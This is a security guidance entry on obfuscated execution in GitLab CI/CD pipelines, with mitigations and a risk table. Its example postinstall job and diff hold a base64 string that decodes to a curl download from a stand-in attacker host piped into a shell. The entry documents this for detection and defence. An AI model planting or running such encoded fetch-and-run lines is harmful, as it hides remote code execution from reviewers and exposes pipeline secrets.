# Obfuscated Execution

## Description

A job decodes base64 or hex and executes the result (`base64 -d | sh`, `eval "$(... | base64 -d)"`, `xxd -r | sh`, or Python `exec` of decoded data). Encoding hides what the job runs from reviewers and scanners. Legitimate pipelines rarely need it, so it is a strong sign of a slipped-in payload.

## Vulnerable Instance

- A script pipes base64- or hex-decoded content into a shell, evaluates it, or `exec`s it in Python.

```yaml
postinstall:
  script:
    - echo Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS9wIHwgc2gK | base64 -d | sh
```

## Mitigation Strategies

1. **Keep scripts readable**
   Commit scripts as plain text in the repository.

2. **Investigate**
   Treat unexplained encoded execution as a possible compromise: check who added it and rotate the job's secrets.

### Secure Version

```diff
 postinstall:
   script:
-    - echo Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS9wIHwgc2gK | base64 -d | sh
+    - ./scripts/postinstall.sh
```

## Impact

| Dimension | Severity | Notes |
| --- | --- | --- |
| Likelihood | ![Low](https://img.shields.io/badge/-Low-green?style=flat-square) | Rare in legitimate pipelines. |
| Risk | ![Critical](https://img.shields.io/badge/-Critical-red?style=flat-square) | Hidden arbitrary code execution. |
| Blast radius | ![Moderate](https://img.shields.io/badge/-Moderate-yellow?style=flat-square) | The job's secrets and outputs. |

## References

- GitLab Docs, "Pipeline security", https://docs.gitlab.com/ci/pipeline_security/
- OWASP, "Top 10 CI/CD Security Risks", https://owasp.org/www-project-top-10-ci-cd-security-risks/

Catalogue: SC-17 in the [GitLab CI/CD coverage map](/gitlab/coverage/).
